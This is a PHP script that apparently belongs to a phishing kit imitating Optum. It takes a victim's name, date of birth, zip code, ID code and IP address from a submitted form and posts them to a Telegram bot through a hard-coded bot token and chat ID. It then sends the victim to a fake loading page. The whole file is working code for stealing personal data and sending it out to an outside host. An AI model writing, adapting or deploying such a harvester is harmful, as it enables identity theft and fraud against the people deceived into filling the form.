<?php

// Retrieve user's IP address
$ip = $_SERVER['REMOTE_ADDR'];

// Construct the message
$message .= "first uname: " . $_POST['firstname'] . "\n";
$message .= "last Name: " . $_POST['lastname'] . "\n";
$message .= "date of birth: " . $_POST['dob'] . "\n";
$message .= "zip code: " . $_POST['zipcode'] . "\n";
$message .= "id-code: " . $_POST['idcode'] . "\n";
$message .= "IP: " . $ip . "\n";

// Telegram bot API endpoint and token
$botToken = '7307379392:AAGJUugYwwTJi0Cre1dfb4srkDhoGTj8Yks'; // Replace with your bot token
$chatId = '6763123202'; // Replace with your chat ID
$sendMessageUrl = "https://api.telegram.org/bot{$botToken}/sendMessage";

// Data to be sent to the Telegram bot API
$data = array(
    'chat_id' => $chatId,
    'text' => $message
);

// Initialize cURL session
$ch = curl_init($sendMessageUrl);

// Set cURL options
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

// Execute cURL session
$response = curl_exec($ch);

// Close cURL session
curl_close($ch);

// Redirect to Google after 2 seconds
header("refresh:2;url=/optum/loading_page.htm");
// Ensure no further output is sent after the header
exit;

?>
